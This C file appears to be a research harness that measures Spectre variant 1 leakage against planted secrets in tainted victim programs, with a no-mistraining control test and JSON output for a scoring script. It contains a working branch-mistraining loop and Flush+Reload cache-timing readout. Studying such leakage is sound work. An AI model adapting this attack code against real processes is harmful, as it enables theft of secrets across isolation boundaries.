/*
 * Proof-of-concept harness, planted-pointer front end (V1, tainted-victim programs).
 *
 * Prereg amendment 2026-12-13 (second, third, fourth). One binary = this file + core/core.c
 * (branch harness/poc) + one tainted victim exporting `gadget` + syms.s (its world symbols at the
 * addresses oracle/archleak/tainted.py pins). The world (all memory below 8 MB the victim can
 * reach) is mapped at those same addresses; this binary's own code and data sit above 1 GB
 * (-Wl,-Ttext-segment=0x40000000), so the lift's addresses (oracle/harness/pointer/lift.py) are
 * the run's addresses.
 *
 *   test 2: train with the lift's in-bounds inputs, attack with its out-of-bounds input; the
 *           planted value must come back as the alphabet line its transmit touches.
 *   test 1: speculation off = the out-of-bounds input only, no mistraining. A recovery here
 *           means the sample is broken.
 *
 * Only measures: one JSON line per process in the contract front end's shape (secret = planted
 * alphabet index, values = alphabet size), so oracle/harness/verdicts.py score_contract() scores it.
 */
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <x86intrin.h>

#include "../core/core.h"

#ifndef MAP_FIXED_NOREPLACE
#define MAP_FIXED_NOREPLACE 0x100000
#endif

/* world layout: oracle/archleak/tainted.py and oracle/harness/pointer/lift.py */
#define WORLD_END 0x800000UL
#define PAGE0_END 0x10000UL
#define SZ_ADDR 0x300000UL
#define ARR_ADDR 0x300040UL
#define SECRET_ADDR (ARR_ADDR + 16)
#define WINDOW_END (ARR_ADDR + 2048)
#define PUBLIC_LO (ARR_ADDR - 512)
#define PUBLIC_PTR 0x610800UL
#define CALIB_LINE 0x7FF000UL
#define MAXK 64

/* The victim switches %rsp and %rbp to its own world stack and frame and clobbers callee-saved
 * registers; call it through a shim that saves and restores them. */
void gadget(size_t x);
void call_gadget(size_t x);
__asm__(".text\n.globl call_gadget\ncall_gadget:\n"
        "push %rbx\npush %rbp\npush %r12\npush %r13\npush %r14\npush %r15\nsub $8, %rsp\n"
        "call gadget\n"
        "add $8, %rsp\npop %r15\npop %r14\npop %r13\npop %r12\npop %rbp\npop %rbx\nret\n");

static int K, word_mode, n_train, train_x[16], needs_page0;
static size_t attack_x;
static uint64_t value[MAXK], line_addr[MAXK];
static int trials = 32, rounds = 200, train_per = 5;
static uint64_t thr;

static int read_params(const char *path) {
    FILE *f = fopen(path, "r");
    if (!f) return -1;
    char mode[16];
    if (fscanf(f, "mode %15s x %zu page0 %d train %d", mode, &attack_x, &needs_page0, &n_train) != 4) return -1;
    if (n_train < 1 || n_train > 16) return -1;
    for (int i = 0; i < n_train; i++) if (fscanf(f, "%d", &train_x[i]) != 1) return -1;
    if (fscanf(f, " K %d", &K) != 1 || K < 2 || K > MAXK) return -1;
    for (int i = 0; i < K; i++)
        if (fscanf(f, "%llx %llx", (unsigned long long *)&value[i], (unsigned long long *)&line_addr[i]) != 2) return -1;
    word_mode = !strcmp(mode, "word");
    fclose(f);
    return 0;
}

static int map_world(void) {
    uintptr_t lo = needs_page0 ? 0 : PAGE0_END;
    void *p = mmap((void *)lo, WORLD_END - lo, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE, -1, 0);
    if (p != (void *)lo) return -1;
    /* Write every page once. An anonymous page that is only ever read maps to the kernel's
     * shared zero page, so every untouched alphabet line would be the same physical line and
     * one reload would make all of them hit (run default_261217_142331, amendment fifth). */
    for (uintptr_t a = lo; a < WORLD_END; a += 4096) *(volatile uint8_t *)a = 0;
    return 0;
}

/* public fill (amendment third), sz, and the planted window; same for every plant except the
 * window. Rewritten before every round: training runs may store into the world. */
static void set_world(uint64_t v) {
    if (word_mode) {
        for (uintptr_t a = PUBLIC_LO; a < SECRET_ADDR; a += 8) *(volatile uint64_t *)a = PUBLIC_PTR;
        for (uintptr_t a = SECRET_ADDR; a < WINDOW_END; a += 8) *(volatile uint64_t *)a = v;
    } else {
        memset((void *)PUBLIC_LO, 0, SECRET_ADDR - PUBLIC_LO);
        memset((void *)SECRET_ADDR, (int)(v & 0xFF), WINDOW_END - SECRET_ADDR);
    }
    *(volatile uint64_t *)SZ_ADDR = 16;
    _mm_mfence();
}

static void delay(void) {
    for (volatile int z = 0; z < 100; z++) {}
}

static void flush_alphabet(void) {
    for (int i = 0; i < K; i++) _mm_clflush((void *)line_addr[i]);
}

static void round_once(int tries, int mistrain, int *hits, int *order, uint64_t v) {
    set_world(v);
    flush_alphabet();
    _mm_mfence();
    size_t training_x = (size_t)train_x[tries % n_train];
    for (int j = 6 * train_per - 1; j >= 0; j--) {
        _mm_clflush((void *)SZ_ADDR);
        _mm_mfence();
        delay();
        size_t x = attack_x;
        if (mistrain) { /* branchless: every (train_per+1)-th call is the attack input */
            x = ((j % (train_per + 1)) - 1) & ~0xFFFFUL;
            x = (x | (x >> 16));
            x = training_x ^ (x & (attack_x ^ training_x));
        }
        call_gadget(x);
    }
    hc_shuffle(order, K);
    for (int i = 0; i < K; i++) {
        int k = order[i];
        if (hc_time_access((volatile uint8_t *)line_addr[k]) <= thr) hits[k]++;
    }
}

int main(int argc, char **argv) {
    const char *name = "?", *params = 0;
    int test = 2, cpu = 2;
    uint64_t seed = 0;
    for (int i = 1; i + 1 < argc; i += 2) {
        const char *k = argv[i], *v = argv[i + 1];
        if (!strcmp(k, "--test")) test = atoi(v);
        else if (!strcmp(k, "--name")) name = v;
        else if (!strcmp(k, "--params")) params = v;
        else if (!strcmp(k, "--cpu")) cpu = atoi(v);
        else if (!strcmp(k, "--seed")) seed = strtoull(v, 0, 10);
        else if (!strcmp(k, "--trials")) trials = atoi(v);
        else if (!strcmp(k, "--rounds")) rounds = atoi(v);
        else if (!strcmp(k, "--train-per")) train_per = atoi(v);
        else { fprintf(stderr, "unknown arg %s\n", k); return 2; }
    }
    if (test != 1 && test != 2) { fprintf(stderr, "--test must be 1 or 2\n"); return 2; }
    if (trials < 1 || trials > 64) { fprintf(stderr, "--trials must be 1..64\n"); return 2; }
    if (!params || read_params(params)) { fprintf(stderr, "bad or missing --params\n"); return 2; }
    int floor_hits = rounds / 100 > 4 ? rounds / 100 : 4;
    int mistrain = test == 2;
    int pinned = hc_pin_cpu(cpu) == 0;
    int mapped = map_world() == 0;

    if (!seed) seed = hc_default_seed();
    hc_seed(seed);
    double t0 = hc_now();
    uint64_t hit_med = 0, miss_med = 0;
    int calib_ok = 0;
    if (mapped) {
        memset((void *)CALIB_LINE, 1, 64);
        calib_ok = hc_calibrate((volatile uint8_t *)CALIB_LINE, &hit_med, &miss_med, &thr);
#ifdef SMOKE /* emulator smoke test only (no timing): exercise the victim path, never a verdict */
        calib_ok = 1;
        thr = 0;
#endif
    }
    int ran = mapped && calib_ok;
    int sec[64], best[64], best_hits[64], second_hits[64], order[MAXK];
    for (int i = 0; i < K; i++) order[i] = i;
    for (int t = 0; ran && t < trials; t++) {
        int hits[MAXK] = {0};
        int s = (int)(hc_rand() % (uint64_t)K);
        for (int r = 0; r < rounds; r++) round_once(r, mistrain, hits, order, value[s]);
        int bi = 0, second = 0;
        for (int k = 1; k < K; k++) if (hits[k] > hits[bi]) bi = k;
        for (int k = 0; k < K; k++) if (k != bi && hits[k] > second) second = hits[k];
        sec[t] = s;
        best[t] = bi;
        best_hits[t] = hits[bi];
        second_hits[t] = second;
    }
    double secs = hc_now() - t0;

    printf("{\"frontend\":\"pointer\",\"gadget\":\"%s\",\"class\":\"v1\",\"test\":%d,\"speculation_off\":\"%s\","
           "\"register_shim\":0,\"pinned\":%d,\"cpu\":%d,\"mapped\":%d,\"page0\":%d,\"calib_ok\":%d,\"ran\":%d,"
           "\"bytes\":%d,\"values\":%d,\"rounds\":%d,\"floor\":%d,\"train_per\":%d,\"attack_x\":%zu,"
           "\"seed\":%llu,\"hit_med\":%llu,\"miss_med\":%llu,\"thr\":%llu,\"seconds\":%.3f,",
           name, test, test == 1 ? "no_mistraining" : "none", pinned, cpu, mapped, needs_page0, calib_ok, ran,
           trials, K, rounds, floor_hits, train_per, attack_x, (unsigned long long)seed,
           (unsigned long long)hit_med, (unsigned long long)miss_med, (unsigned long long)thr, secs);
    int n = ran ? trials : 0;
    hc_print_int_array(stdout, "secret", sec, n);
    printf(",");
    hc_print_int_array(stdout, "best", best, n);
    printf(",");
    hc_print_int_array(stdout, "best_hits", best_hits, n);
    printf(",");
    hc_print_int_array(stdout, "second_hits", second_hits, n);
    printf("}\n");
    return 0;
}
